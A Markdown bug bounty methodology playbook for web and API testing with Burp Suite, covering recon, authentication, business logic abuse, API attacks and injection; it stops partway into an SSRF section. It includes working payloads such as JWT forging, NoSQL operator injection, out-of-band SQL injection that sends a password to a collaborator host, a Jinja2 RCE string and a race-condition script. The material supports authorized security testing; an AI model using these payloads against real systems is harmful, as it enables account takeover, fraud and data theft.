# 🎯 Elite Bug Bounty Methodology
## Private Red Team Playbook — Web & API | Intermediate → Advanced

> **Classification:** Internal Use Only
> **Stack:** Burp Suite Pro · Web · API · Business Logic
> **Audience:** Intermediate → Advanced Bug Bounty Hunters
> **Last Updated:** 2025

---

## 🗺 Master Testing Flow

```
[Scope Intake] → [Asset Discovery] → [Architecture Mapping] → [Auth Surface]
       ↓                                                              ↓
[Feature Inventory] ←————————————————————————————— [Role & Permission Mapping]
       ↓
[Business Logic Modeling] → [State Machine Mapping] → [Abuse Case Generation]
       ↓
[API Surface] → [Endpoint Enumeration] → [Schema Analysis] → [Fuzzing]
       ↓
[Injection Surface] → [IDOR / ACL] → [Race Conditions] → [File Handling]
       ↓
[Client-Side] → [Chaining Assessment] → [Severity Maximization] → [Report]
```

---

## 📋 Master Checklist Template

- [ ] Scope reviewed and ingested
- [ ] All subdomains and asset types identified
- [ ] Architecture and tech stack fingerprinted
- [ ] Authentication flows fully mapped
- [ ] All user roles documented
- [ ] Business logic workflows diagrammed
- [ ] API schema obtained or reconstructed
- [ ] All parameter types fuzzed
- [ ] Race conditions tested on state-changing endpoints
- [ ] File upload vectors tested
- [ ] Client-side attack surface reviewed
- [ ] All bugs chained for maximum impact
- [ ] CVSS scored and severity argued
- [ ] Report drafted with full reproduction steps

---

# 1. Recon & Asset Discovery

## 🎯 Objective
Build the most complete picture of the attack surface before touching a single endpoint. Recon quality is directly correlated with finding quality.

## 🧠 Mindset Strategy
Think like a product manager mapping product infrastructure, not like a scanner. Every asset has a reason to exist. Ask: *what does this subdomain do? Who uses it? What data does it touch?*

## 🛠 Burp Suite Pro Workflow
- Set scope in **Target > Scope** before any browsing
- Enable **Proxy > Intercept** for manual walkthrough
- Use **Logger** tab to capture all passive traffic during recon browsing
- Add discovered assets to scope incrementally

## 🔎 Step-by-Step Testing Process

### Phase 1 — Passive Recon
```bash
# Subdomain enumeration
subfinder -d target.com -all -recursive | tee subs.txt
amass enum -passive -d target.com >> subs.txt
assetfinder --subs-only target.com >> subs.txt
sort -u subs.txt -o subs.txt

# DNS resolution
cat subs.txt | dnsx -silent -a -resp | tee resolved.txt

# Historical URLs
gau target.com | tee gau.txt
waybackurls target.com >> gau.txt
katana -u https://target.com -d 5 -jc | tee katana.txt
```

### Phase 2 — Active Recon
```bash
# HTTP probing
cat resolved.txt | httpx -silent -status-code -title -tech-detect -o live.txt

# Screenshot for visual recon
gowitness file -f live.txt -P screenshots/

# Port scanning
naabu -l resolved.txt -top-ports 1000 -o ports.txt

# JS file extraction
cat live.txt | getJS --complete | tee js_files.txt
cat js_files.txt | xargs -I{} curl -s {} | grep -E "(api|endpoint|token|secret|key)" | tee js_secrets.txt
```

### Phase 3 — Intelligence Gathering
- Search GitHub for `org:targetname` secrets, tokens, API keys
- Check `target.com/.git/` exposure
- Review `robots.txt`, `sitemap.xml`, `security.txt`
- Check `/.well-known/` directory
- Search Shodan/Censys for infrastructure exposure
- Review job postings for tech stack leaks

## ⚠️ Common Mistakes
- Starting testing before completing recon → missed high-impact assets
- Not reviewing JS files → critical API endpoints and keys hidden inside
- Ignoring mobile app endpoints → often have weaker validation
- Skipping old subdomains → legacy systems with no WAF

## 💡 Advanced Testing Ideas
- Permutation-based subdomain bruteforce: `alterx -l subs.txt | dnsx`
- DNS zone transfer attempts: `dig axfr @ns1.target.com target.com`
- ASN enumeration to find non-obvious IP ranges
- Cloud bucket enumeration: `cloud_enum -k targetname`
- Search for leaked credentials in breach data correlated to target domains

## ✅ Checklist
- [ ] Subdomain enumeration (passive + active)
- [ ] DNS resolution completed
- [ ] All live hosts HTTP probed
- [ ] Port scanning on non-standard ports
- [ ] JavaScript files extracted and analyzed
- [ ] GitHub dorking completed
- [ ] Cloud storage enumeration
- [ ] robots.txt / sitemap reviewed
- [ ] Shodan/Censys infrastructure review
- [ ] Mobile app decompiled and endpoints extracted

---

# 2. Target Mapping & Architecture Analysis

## 🎯 Objective
Understand the backend architecture, tech stack, trust boundaries, and data flows before writing a single request. Architecture understanding directly informs which attack classes are viable.

## 🧠 Mindset Strategy
Think in terms of **trust zones**. Where does user-controlled data cross a trust boundary? Where does the backend make assumptions about client state? Every assumption is a potential vulnerability.

## 🛠 Burp Suite Pro Workflow
- Use **Target > Site Map** to build a visual inventory of the application
- Right-click interesting paths → **Send to Repeater** to annotate and organize
- Enable **Engagement Tools > Find Comments** and **Find Scripts**
- Use **Comparer** to diff responses between roles

## 🔎 Step-by-Step Testing Process

### Tech Stack Fingerprinting
| Signal | Method |
|---|---|
| Response headers | `Server`, `X-Powered-By`, `X-AspNet-Version` |
| Cookies | Framework session cookie patterns |
| Error messages | Stack traces reveal framework/DB |
| File extensions | `.php`, `.aspx`, `.jsp` in URLs |
| JS libraries | Check loaded scripts |
| HTTP/2 vs HTTP/1.1 | Infrastructure indicator |
| CDN detection | `CF-Ray`, `X-Cache`, `Via` headers |

### Architecture Mapping
1. Identify **microservice boundaries** — different subdomains often = different services with different validation
2. Map **API gateway** presence — what gets stripped/added at the gateway layer?
3. Identify **load balancer behavior** — does state persist across requests?
4. Trace **auth token flow** — where is it validated? Per service or centralized?
5. Identify **internal services** via error messages, redirects, and SSRF

### Data Flow Mapping
```
User Input → [WAF?] → [API Gateway?] → [Service] → [Database]
                                           ↓
                                    [Internal Services?]
                                           ↓
                                    [Third-Party APIs?]
```

## ⚠️ Common Mistakes
- Assuming all subdomains use the same auth backend
- Ignoring internal API references in JS files
- Not testing HTTP/2 specific behaviors
- Missing backend service version disclosures in error pages

## 💡 Advanced Testing Ideas
- Force error conditions to expose stack traces: invalid content types, malformed JSON, unexpected HTTP methods
- Use `X-Forwarded-Host` manipulation to test internal routing
- Test `Host` header injection for SSRF and cache poisoning setup
- Compare behavior between direct API calls and UI-triggered calls

## ✅ Checklist
- [ ] Full tech stack fingerprinted
- [ ] All services and microservices mapped
- [ ] Auth token flow traced end-to-end
- [ ] Internal service references catalogued
- [ ] CDN / WAF / API gateway identified
- [ ] Error conditions tested for disclosure
- [ ] Trust boundaries documented

---

# 3. Authentication & Authorization Testing

## 🎯 Objective
Identify every way authentication can be bypassed, weakened, or manipulated. Authorization is tested separately in Section 7 (IDOR/ACL).

## 🧠 Mindset Strategy
Authentication systems are built by developers who assume users are honest. Your job is to think about every state the auth system can be in and test the transitions between states.

## 🛠 Burp Suite Pro Workflow
- **Repeater:** Replay requests with modified tokens, missing headers, swapped cookies
- **Intruder (Sniper):** Credential stuffing, username enumeration on login
- **Macros:** Automate login for session handling in complex flows
- **Session Handling Rules:** Maintain valid session during scanning of post-auth surfaces
- **Comparer:** Diff valid vs invalid token responses

## 🔎 Step-by-Step Testing Process

### Login Endpoint Hardening
```
Test: Username enumeration
→ Compare response body, timing, and status between valid/invalid usernames
→ Check both JSON error messages and HTML responses
→ Test with capitalization variants: user@test.com vs User@test.com

Test: Account lockout bypass
→ Use X-Forwarded-For rotation to reset lockout counters
→ Try IP rotation via headers: X-Real-IP, X-Originating-IP, CF-Connecting-IP
→ Interleave valid login between failed attempts

Test: Password reset flow
→ Capture reset token, check entropy
→ Test token expiry: does it expire after use? After N minutes?
→ Test host header injection in reset emails
→ Test if token is reusable across accounts
→ Test for IDOR in reset: change email param to victim address
```

### Multi-Factor Authentication
```
Test: MFA bypass via response manipulation
→ Capture MFA check response → manipulate success flag → replay

Test: MFA code reuse
→ Submit same TOTP code twice in rapid succession

Test: MFA on alternative flows
→ Does OAuth login skip MFA? Does API key auth skip MFA?

Test: Backup code exhaustion / enumeration
→ 8-digit numeric backup codes: test rate limiting
```

### Session Management
```
Test: Cookie attributes
→ Secure, HttpOnly, SameSite flags
→ Domain scope: .target.com vs target.com

Test: Session fixation
→ Set session cookie before auth, check if same value persists post-auth

Test: Concurrent sessions
→ Log in from two accounts, use Token A with Session B context

Test: Token predictability
→ Collect 10 JWTs, check header/payload for guessable values
→ Test alg:none, RS256→HS256 confusion
→ Test kid header injection: ../../../dev/null, SQLi in kid
```

### JWT Deep Dive
```python
# Decode without verification
import jwt
token = "eyJ..."
decoded = jwt.decode(token, options={"verify_signature": False})

# Test alg:none
header = {"alg": "none", "typ": "JWT"}
# Forge payload with elevated role, sign with empty string
```

| JWT Attack | Description | Burp Tool |
|---|---|---|
| `alg:none` | Remove signature entirely | Repeater + Decoder |
| RS256→HS256 | Sign with public key as HMAC secret | Repeater + custom extension |
| `kid` injection | Path traversal or SQLi in key ID | Repeater + Intruder |
| `jku`/`x5u` | Point to attacker-controlled JWKS | Collaborator + Repeater |
| Weak secret | Brute-force HMAC secret | hashcat + jwt_tool |
| Claims manipulation | Modify `sub`, `role`, `exp` | Decoder + Repeater |

## ⚠️ Common Mistakes
- Testing only the primary login, not OAuth flows, API key auth, SSO
- Not testing password reset flows for IDOR
- Missing MFA bypass via direct API calls that skip the MFA step
- Ignoring session invalidation on logout and password change

## 💡 Advanced Testing Ideas
- Test if authenticated API endpoints accept unauthenticated requests with no `Authorization` header (returns 200 instead of 401)
- Test account takeover via email change + unverified state
- Test pre-auth SSRF via password reset host injection
- Test SAML response manipulation for SSO environments
- Test OAuth `redirect_uri` validation: exact match? Prefix match? Regex match?

## ✅ Checklist
- [ ] Username enumeration tested
- [ ] Brute force / lockout bypass tested
- [ ] Password reset flow audited (token, host injection, IDOR)
- [ ] MFA bypass via response manipulation
- [ ] MFA bypass via alternative login paths
- [ ] JWT attacks: alg:none, key confusion, kid injection, jku/x5u
- [ ] Session fixation tested
- [ ] Concurrent session behavior tested
- [ ] OAuth redirect_uri validation tested
- [ ] SAML response manipulation (if applicable)
- [ ] Session invalidation on logout/password change tested

---

# 4. Business Logic Testing ⭐ ELITE TIER

## 🎯 Objective
Exploit the gap between what developers *intended* the application to do and what it *actually* does when inputs, sequences, or states are manipulated. Business logic bugs are the highest ROI finding class in modern bug bounty because scanners can't find them.

## 🧠 Mindset Strategy

> **The Core Principle:** Every backend makes assumptions. Your job is to find and violate those assumptions.

Think like a **product manager turned attacker**. For every feature, ask:
1. What is this feature supposed to do?
2. What assumptions does the backend make about the client state?
3. What happens if those assumptions are false?
4. What user story does this implement — and how can the story be abused?

**Threat Modeling Per Feature:**
```
Feature: Coupon code redemption
→ Assumption: One coupon per order
→ Assumption: User cannot modify price after coupon applied
→ Assumption: Coupon is invalidated after use
→ Attack: Race condition to apply twice | Replay after deletion | Parameter pollution
```

## 🛠 Burp Suite Pro Workflow
- **Repeater:** Primary tool — manipulate single requests, observe state changes
- **Intruder (Cluster Bomb):** Multi-parameter fuzzing for logic states
- **Turbo Intruder:** Race conditions in business logic
- **Macros:** Automate multi-step flow setup before reaching test step
- **Session Handling Rules:** Maintain context across multi-step flows
- **Comparer:** Diff state before/after manipulation

---

## 4.1 Price Manipulation

### Attack Surface
Any endpoint that submits, calculates, or confirms a price.

### Testing Methodology
```
Step 1: Identify all price-related parameters
→ Search Burp Logger for: price, amount, total, cost, fee, discount

Step 2: Test direct price manipulation
→ Intercept checkout POST → change price to 0, 1, -1, 0.001
→ Submit and observe: is price taken from client or recalculated server-side?

Step 3: Test currency confusion
→ Change currency code: USD → currency with lower value
→ Test: {"amount": 100, "currency": "IDR"} when intended currency is USD

Step 4: Test quantity × price attacks
→ Set quantity to 0 → does total become 0?
→ Set quantity to negative → does total subtract?
→ Set quantity to float: 0.5, 1.1 → does rounding create discrepancy?

Step 5: Test cart manipulation between pricing and checkout
→ Add item at discounted price, modify item after price update
→ Test: add item → checkout → manipulate price → confirm
```

### Burp Repeater Workflow
```
Request 1 (Capture): POST /api/cart/add
{"product_id": 123, "quantity": 1, "price": 99.99}

Manipulation: Change price → 0.01
Observe: Does order confirm at $0.01?

Request 2 (Capture): POST /api/checkout/confirm
{"order_id": "abc", "total": 99.99}

Manipulation: Change total → 0.01
Observe: Is total validated server-side or taken from request?
```

---

## 4.2 Workflow Abuse

### State Machine Mapping
Before testing, map every possible workflow state:

```
[State 1: Cart] → [State 2: Checkout] → [State 3: Payment] → [State 4: Confirmed]
                          ↕                      ↕
                    [Can we skip?]      [Can we replay?]
```

### Testing Methodology
```
Test: Step skipping
→ Capture URLs/requests for each step
→ Attempt to reach State 4 directly without completing State 3
→ Test: complete State 1, jump to State 4 endpoint

Test: Step repeating
→ Complete workflow → attempt to replay State 3 (payment) without State 4 (fulfillment)

Test: Step reversal
→ Complete to State 4 → attempt to re-access State 2 → modify → re-submit

Test: Parallel workflows
→ Initiate two workflows in parallel → complete one → observe if the other is now in an invalid but exploitable state
```

---

## 4.3 State Machine Bypass

### Detection Strategy
```
1. Map all application states for a given resource (order, account, subscription)
2. Identify which HTTP requests cause state transitions
3. Test sending State N+2 request without completing State N+1
4. Test sending state transition requests in reverse order
5. Test sending state transition requests multiple times (idempotency)
```

### Example Attack Patterns
| State Machine | Bypass Technique | Expected Finding |
|---|---|---|
| Order lifecycle | Skip payment step | Free order |
| Account verification | Skip email verify | Unverified account with full access |
| Subscription upgrade | Skip payment confirmation | Free upgrade |
| Password reset | Replay token after use | Account takeover |
| 2FA enrollment | Skip verification step | 2FA disabled |
| KYC verification | Access post-KYC features pre-completion | Compliance bypass |

---

## 4.4 Multi-Step Flow Manipulation

### Burp Macro Setup for Multi-Step Flows
```
Burp Settings → Sessions → Macros → Add

Step 1: Record macro navigating to the flow entry point
Step 2: Define parameter extraction rules (CSRF tokens, session tokens)
Step 3: Apply macro to session handling rule scoped to target endpoint
Step 4: Test manipulation of intermediate steps
```

### Attack Patterns
```
Test: Modify hidden state parameters between steps
→ Step 1 sets: {"step": 1, "validated": false, "user_id": 123}
→ Manipulate before Step 2: {"step": 2, "validated": true, "user_id": 456}

Test: Replay step N-1 after completing step N
→ Did completion of step N invalidate step N-1?

Test: Submit step N with data from a different session
→ Initiate flow in Session A, complete payment step in Session B
→ Does confirmation step in Session A inherit Session B's payment data?
```

---

## 4.5 Privilege Escalation via Logic

### Attack Surface
Any feature where user role or permission level is determined by application state, not just by authentication.

### Testing Methodology
```
Test: Role parameter manipulation
→ Find where role is transmitted in request body or headers
→ Change: {"role": "user"} → {"role": "admin"}
→ Check: Is role validated server-side on each request?

Test: Feature flag manipulation
→ Identify feature flags in response: {"beta_features": false, "admin_panel": false}
→ Replay requests with: {"beta_features": true, "admin_panel": true}

Test: Elevation via indirect parameter
→ Change account type parameter in profile update
→ Change subscription_tier in a non-subscription endpoint
→ Change organization_role in org member update
```

---

## 4.6 Coupon & Discount Abuse

### Testing Methodology
```
Test 1: Race condition on single-use coupons
→ Send 2-50 concurrent redemption requests for same coupon
→ Use Turbo Intruder: last_byte_sync technique
→ Observe: are multiple redemptions recorded before lock?

Test 2: Coupon stacking
→ Apply multiple coupon codes simultaneously
→ Test parameter pollution: coupon=CODE1&coupon=CODE2
→ Test JSON array: {"coupon": ["CODE1", "CODE2"]}

Test 3: Coupon replay after cancellation
→ Apply coupon → cancel order → re-order → reapply coupon
→ Is coupon marked as used on cancellation or on completion?

Test 4: Negative discount
→ Coupon value: -100 → does price increase? (Reveals math direction)
→ Use Intruder to fuzz coupon value field if editable

Test 5: Cross-account coupon reuse
→ Apply coupon in Account A → capture coupon_id → replay in Account B
→ Are coupons tied to user ID or just marked globally used?
```

---

## 4.7 Payment Bypass

### Testing Patterns
```
Test 1: Payment step skip
→ Initiate checkout → skip POST /payment → POST /confirm directly
→ Does confirm endpoint validate payment completion?

Test 2: Payment token replay
→ Complete payment → capture payment token → use for second order
→ Are payment tokens single-use?

Test 3: Free trial abuse
→ Start trial → cancel before charge → re-register with slight variation
→ Test: same email + new card, same card + new email, same user + new org

Test 4: Webhook manipulation (if applicable)
→ If payment webhook from Stripe/PayPal is used:
→ Test: can you forge a payment.success webhook?
→ Test: does the app validate webhook signature?

Test 5: Integer overflow / underflow on payment
→ Amount: 9999999999999 → does it overflow to negative?
→ Amount: 0.00001 → does it round to 0 and pass as free?
```

---

## 4.8 Order Lifecycle Manipulation

```
States: draft → pending → processing → shipped → delivered → refunded

Test: Request refund on non-delivered order
Test: Transition directly from pending → refunded
Test: Re-open a refunded order
Test: Modify order contents after payment confirmed
Test: Duplicate order via request replay (idempotency testing)
Test: Cancel order after shipping, retain goods + get refund
```

---

## 4.9 Hidden Parameter Exploitation

### Discovery Methodology
```
Step 1: Analyze all requests in Burp Logger for parameter patterns
Step 2: Check JS files for parameter names used in API calls
Step 3: Use Burp Param Miner extension:
   → Right-click request → Extensions → Param Miner → Guess Params
   → Enable: headers, body params, query params

Step 4: Test discovered parameters
→ Common hidden params: debug=true, admin=1, test=true, internal=true
→ Role params: is_admin, is_staff, account_type, tier
→ State params: verified=true, status=active, approved=true

Step 5: Test parameter precedence
→ If param exists in URL AND body, which takes precedence?
→ POST /api/user?role=admin with body {"role": "user"} → which wins?
```

---

## 4.10 HTTP Method Manipulation

```
Test: Switch POST → PUT (idempotency bypass)
Test: Switch PUT → PATCH (partial update enabling full bypass)
Test: Switch DELETE → GET (does it delete but return 200 OK?)
Test: Use OPTIONS to discover allowed methods
Test: Use HEAD to test auth without response body
Test: Use TRACE/TRACK (legacy XST)
Test: Override via headers: X-HTTP-Method-Override: DELETE
```

---

## 4.11 Negative Value & Limit Bypass Attacks

```
Test: Negative quantities
→ {"quantity": -1} → Does balance increase?
→ {"transfer_amount": -100} → Does recipient lose funds?

Test: Zero values
→ {"price": 0, "quantity": 0} → Does order process?

Test: Float precision abuse
→ {"amount": 0.1 + 0.2} → Floating point rounding
→ {"amount": 9.99} when validation checks > 10: does 9.999 pass?

Test: Limit bypass
→ Max file size: send Content-Length header smaller than actual body
→ Max iterations: send step=-1 to reverse counter
→ Max quantity: test overflow: {"quantity": 4294967296}
→ String length limits: test 0-length strings, Unicode padding
```

---

## 4.12 Multi-Account Abuse

```
Test: Referral loop
→ Account A refers Account B → Account B refers Account A
→ Do both receive referral credit?

Test: Resource pooling
→ Does free tier limit apply per user or per organization?
→ Create multiple org accounts sharing resources

Test: Permission delegation abuse
→ User A grants User B admin in Org 1
→ Does User B retain admin after being removed?

Test: Cross-account state sharing
→ Does cancelling a shared resource in Account A affect Account B's active session?
```

---

## 4.13 Parameter Pollution

```
Test: Duplicate parameters (same name, different values)
GET /api/user?role=user&role=admin

Test: Array injection
POST body: {"role": "user"} → {"role": ["user", "admin"]}

Test: JSON injection in URL params
GET /api/search?filter={"type":"admin"}

Test: Nested object manipulation
{"address": {"street": "123 Main", "type": "billing"}}
→ Add: {"address": {"street": "123 Main", "type": "billing", "is_primary": true}}
```

---

## 4.14 Replay Attacks

```
Test: Request replay without state change
→ Capture POST /api/transfer → replay 10x
→ Are duplicate transactions prevented?

Test: CSRF token replay
→ Capture CSRF token → use in second request
→ Single-use or session-scoped?

Test: Action token replay
→ Email confirmation link → use twice
→ Password reset token → use after password changed

Test: Idempotency key bypass
→ Change idempotency key on replay → does it process again?
→ Delete idempotency key → does it process without key?
```

---

## 4.15 Race Conditions in Business Logic

*(See also Section 8 for full race condition methodology)*

```
Critical Race Condition Targets:
→ Balance checks before transfers
→ Single-use coupon redemption
→ Rate limit counters
→ Inventory checks before purchase
→ Referral credit assignment

Turbo Intruder Template:
```

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                          concurrentConnections=30,
                          requestsPerConnection=100,
                          pipeline=False)
    for i in range(50):
        engine.queue(target.req, None)

def handleResponse(req, interesting):
    if '200' in req.response:
        table.add(req)
```

---

## 4.16 Partial Object Modification

```
Test: PATCH with partial body
→ Normal PATCH: {"email": "new@test.com"}
→ Attack PATCH: {"email": "new@test.com", "role": "admin", "verified": true}
→ Does the server merge extra fields into the object?

Test: PUT with incomplete body
→ Normal PUT: {"username": "john", "email": "j@test.com", "role": "user"}
→ Attack PUT: {"username": "john", "email": "j@test.com"}
→ Does role revert to default (potentially elevated)?

Test: Mass assignment
→ Send all fields from GET /api/user response back in PUT /api/user
→ Include read-only fields: id, created_at, role, is_admin
```

---

## 4.17 Broken Sequence Validation

```
Technique: Map expected sequence → test alternative sequences

Expected: A → B → C → D
Test:
→ B → C (skip A)
→ A → C (skip B)
→ D (direct)
→ A → B → D (skip C)
→ D → C → B → A (reverse)
→ A → B → B → C (repeat step)
```

---

## 4.18 Account Linking Flaws

```
Test: Link attacker-controlled OAuth account to victim account
→ Initiate OAuth link flow for victim (CSRF on link endpoint)
→ Does linking require email verification?

Test: Pre-hijack via account creation
→ Register account with victim's email before victim registers
→ Link OAuth account → victim registers via OAuth → attacker gains access

Test: Unlink without re-verification
→ Link OAuth → unlink → does session persist?
→ Link phone → unlink → can attacker link their own phone?
```

---

## 4.19 Role Misconfiguration Logic

```
Test: Default role on registration
→ Does registration endpoint accept role parameter?
→ Test: {"email": "x@x.com", "password": "pass", "role": "admin"}

Test: Role inheritance on team invitation
→ Invite user to team → what is their default role?
→ Can inviter set role above their own?

Test: Role on API key creation
→ Create API key → what permissions does it inherit?
→ Can API key have higher permissions than creating user?

Test: Role persistence after org change
→ User is admin in Org A → moves to Org B → retains Org A admin?
```

---

## 🧠 Critical Thinking Prompts for Business Logic

> **For every feature, ask yourself these questions:**

1. What is the single most important assumption this feature makes?
2. What happens if I send this request out of sequence?
3. What would happen if two users sent this request simultaneously?
4. Can I modify a value that should be read-only?
5. Is the authorization check on every step, or just the first step?
6. What does the UI prevent that the API does not?
7. Can I use a feature for a purpose it was never intended for?
8. What is the financial or data impact of abusing this feature?
9. Is there a race condition between the check and the action?
10. Can I chain this with another bug to escalate severity?

## ✅ Business Logic Master Checklist
- [ ] All price-related parameters identified and manipulated
- [ ] Workflow step-skip tested on all multi-step flows
- [ ] State machine mapped and transitions tested out-of-order
- [ ] Coupon/discount race conditions tested
- [ ] Payment bypass via step skip tested
- [ ] Order lifecycle state transitions tested
- [ ] Hidden parameters discovered (Param Miner)
- [ ] HTTP method manipulation tested
- [ ] Negative value attacks tested
- [ ] Multi-account abuse scenarios tested
- [ ] Parameter pollution tested (URL + body + JSON)
- [ ] Replay attacks tested on all state-changing endpoints
- [ ] Race conditions tested on balance/limit/inventory checks
- [ ] PATCH/PUT partial object modification tested
- [ ] Mass assignment tested
- [ ] Broken sequence validation tested
- [ ] Account linking flaw scenarios tested
- [ ] Role escalation via registration/API key tested

---

# 5. API-Specific Testing

## 🎯 Objective
APIs are the primary attack surface in modern applications. They are built faster, documented less, and tested less than UI flows. Every API endpoint is an independent attack surface.

## 🧠 Mindset Strategy
The API doesn't know who you are — it only knows what you send. Every object reference is a potential BOLA. Every action endpoint is a potential BFLA. Every input is potential injection.

## 🛠 Burp Suite Pro Workflow
- **OpenAPI/Swagger Import:** BApp Store → OpenAPI Parser → import spec for full endpoint map
- **Logger:** Filter by `/api/` path to isolate API traffic
- **Repeater Collections:** Organize endpoints by resource type
- **Intruder:** Fuzz object IDs (BOLA), action parameters (BFLA)
- **Collaborator:** OOB detection for SSRF in API params

## 🔎 Step-by-Step Testing Process

### REST API Methodology

#### 1. Endpoint Discovery
```bash
# From JS files
cat js_files.txt | grep -Eo '(api|v[0-9])/[a-zA-Z0-9/_-]+' | sort -u

# From Burp Logger
# Filter: URL contains /api/ → extract unique paths

# API version fuzzing
ffuf -u https://target.com/FUZZ/users -w api_wordlist.txt
# Test: /api/, /api/v1/, /api/v2/, /v1/, /v2/, /rest/, /graphql/

# Content-type based discovery
curl -H "Content-Type: application/json" https://target.com/api/
curl -H "Accept: application/json" https://target.com/api/
```

#### 2. Schema Analysis
```
If Swagger/OpenAPI available:
→ GET /swagger.json, /openapi.json, /api-docs, /swagger/v1/swagger.json
→ Import into Burp via OpenAPI Parser extension
→ Review all endpoints, parameters, and data models

If no schema:
→ Reconstruct from JS files and observed traffic
→ Use Burp Logger to build manual endpoint inventory
→ Test /api/docs, /api/swagger, /api/explorer
```

#### 3. Object ID Enumeration (BOLA)
```
Pattern: GET /api/users/{id}

Test:
→ Change numeric ID: 1, 2, 3, ... (Intruder: Sniper, number payload)
→ Change UUID: use Intruder with UUID wordlist
→ Change to other users' IDs extracted from responses
→ Test indirect references: /api/orders/{order_id} → change to another user's order
→ Test with different HTTP methods: GET, PUT, DELETE on foreign ID

Burp Intruder Config:
→ Attack type: Sniper
→ Payload position: §{id}§
→ Payload type: Numbers (1-1000, step 1)
→ Grep match: other_user_email, foreign_data_indicator
```

#### 4. Function Level Authorization (BFLA)
```
Map all functions by role:

| Endpoint | Admin | Manager | User |
|---|---|---|---|
| GET /api/users | ✓ | ✗ | ✗ |
| DELETE /api/users/{id} | ✓ | ✗ | ✗ |
| POST /api/admin/config | ✓ | ✗ | ✗ |

Test each admin/manager function with user-level credentials
Use Burp's "Match and Replace" to swap session tokens
```

#### 5. Mass Assignment Testing
```
Step 1: GET /api/users/me → note all returned fields
Step 2: POST/PUT /api/users/me with ALL fields from GET response
Step 3: Include fields not expected in write: role, is_admin, verified, balance
Step 4: Observe: are unexpected fields silently applied?
Step 5: Test nested objects: {"profile": {"role": "admin"}}
```

### GraphQL Attack Methodology

#### Introspection & Schema Discovery
```graphql
# Introspection query
{
  __schema {
    types { name kind fields { name type { name kind } } }
    queryType { name fields { name args { name type { name } } } }
    mutationType { name fields { name } }
  }
}

# If introspection disabled, try field suggestion (typo-based discovery):
{ user { nmae } }
# Response: "Did you mean 'name'?" → confirms field exists
```

#### GraphQL Attack Patterns
```graphql
# BOLA via query
{ user(id: "victim_id") { email, phone, ssn } }

# Batch query abuse (rate limit bypass)
[
  {"query": "{ user(id: 1) { email } }"},
  {"query": "{ user(id: 2) { email } }"},
  ...x100
]

# Alias abuse for rate limit bypass
{
  a: login(email: "user@test.com", password: "pass1")
  b: login(email: "user@test.com", password: "pass2")
  c: login(email: "user@test.com", password: "pass3")
}

# Query depth attack (DoS potential)
{ user { orders { items { product { vendor { users { orders { ... } } } } } } } }

# Field duplication
{ user { email email email email } }  # x1000
```

### JWT Attack Methodology

*(See Section 3 for full JWT reference)*

Additional API-specific JWT tests:
```
Test: Missing Authorization header → does API return 200?
Test: Empty Bearer token → Bearer
Test: Invalid JWT format → "not-a-jwt"
Test: Expired JWT → does API validate expiry?
Test: JWT from different environment (staging JWT on prod)
Test: Algorithm confusion between services (microservices JWT)
```

### Rate Limit Bypass
```
Method 1: IP rotation headers
X-Forwarded-For: 1.2.3.X (rotate X with Intruder)
X-Real-IP: 1.2.3.4
CF-Connecting-IP: 1.2.3.4
True-Client-IP: 1.2.3.4

Method 2: User-Agent rotation
Method 3: Endpoint variation
/api/users vs /api/users/ vs /api/Users vs /api/users%20

Method 4: Parameter variation
Add junk params: ?_=1, ?v=1, ?nocache=1

Method 5: HTTP/2 vs HTTP/1.1 switching
Method 6: GraphQL batching for query-per-request limits
```

### API Versioning Abuse
```
Test: Downgrade to older version
→ /api/v3/admin/users → /api/v1/admin/users (may lack auth check)
→ /api/v2/users/{id}/delete → /api/v1/users/{id}/delete

Test: Version in header vs URL
→ Production uses: /api/v2/ with header: API-Version: 2
→ Test: /api/v2/ with header: API-Version: 1 (does server honor header?)

Test: Beta/internal versions
→ /api/beta/, /api/internal/, /api/dev/, /api/test/
```

## ⚠️ Common Mistakes
- Only testing authenticated endpoints and missing pre-auth API functions
- Not testing HTTP DELETE/PUT methods independently
- Ignoring GraphQL even when REST is the primary interface
- Not testing with empty/null authorization tokens

## 💡 Advanced Testing Ideas
- Content-type confusion: `application/json` → `text/xml` → `application/x-www-form-urlencoded`
- Send JSON with XML payload body to trigger parser confusion
- Test API with no Content-Type header (server-side content sniffing)
- Test multipart/form-data for endpoints normally accepting JSON

## ✅ API Testing Checklist
- [ ] All endpoints enumerated (from JS, docs, fuzzing)
- [ ] Swagger/OpenAPI imported to Burp
- [ ] BOLA tested on all object-referencing endpoints
- [ ] BFLA tested: all privileged functions tested with low-priv credentials
- [ ] Mass assignment tested with full object reflection
- [ ] JWT all attack classes tested
- [ ] Rate limiting tested and bypass attempted
- [ ] GraphQL introspection and attack patterns tested
- [ ] API versioning downgrade tested
- [ ] Content-type confusion tested
- [ ] Batch/alias abuse tested (GraphQL)
- [ ] Hidden/undocumented endpoints fuzzed

---

# 6. Injection Attacks

## 🎯 Objective
Find every injection point and identify what backend processor handles the input: SQL, NoSQL, LDAP, OS, XML, SSTI, SSRF. The goal is code execution, data exfiltration, or SSRF into internal systems.

## 🛠 Burp Suite Pro Workflow
- **Scanner:** Active scan specific parameters for SQLi, XSS, XXE
- **Intruder:** Fuzz injection payloads across all parameters
- **Collaborator:** OOB detection for blind SQLi, SSRF, XXE, SSTI
- **Repeater:** Manual injection testing and payload refinement

## 🔎 Testing Process

### SQL Injection
```
Detection:
→ ' → error or behavior change
→ '' → normalizes (string context)
→ 1 AND 1=1 vs 1 AND 1=2 → boolean-based
→ 1; WAITFOR DELAY '0:0:5'-- → time-based (MSSQL)
→ 1 OR SLEEP(5)-- → time-based (MySQL)

OOB with Collaborator:
→ '; EXEC master..xp_dirtree '//collaborator.net/a'--
→ ' UNION SELECT load_file(CONCAT('\\\\',(SELECT password FROM users LIMIT 1),'.collaborator.net\\a'))--
```

### NoSQL Injection
```
MongoDB:
→ {"username": {"$gt": ""}, "password": {"$gt": ""}}
→ {"username": {"$regex": ".*"}, "password": {"$regex": ".*"}}
→ username[$gt]=&password[$gt]=  (URL-encoded operator injection)

Operator injection:
→ {"$where": "this.username == 'admin' && sleep(5000)"}
```

### SSTI (Server-Side Template Injection)
```
Detection payloads:
→ {{7*7}} → 49 (Jinja2, Twig)
→ ${7*7} → 49 (FreeMarker, Thymeleaf)
→ <%= 7*7 %> → 49 (ERB)
→ #{7*7} → 49 (Ruby)

Exploitation:
→ Jinja2 RCE: {{config.__class__.__init__.__globals__['os'].popen('id').read()}}
→ Use Burp Collaborator for OOB confirmation
```

### SSRF
```
Detection:
→ Any parameter containing URLs, IPs, hostnames, or paths
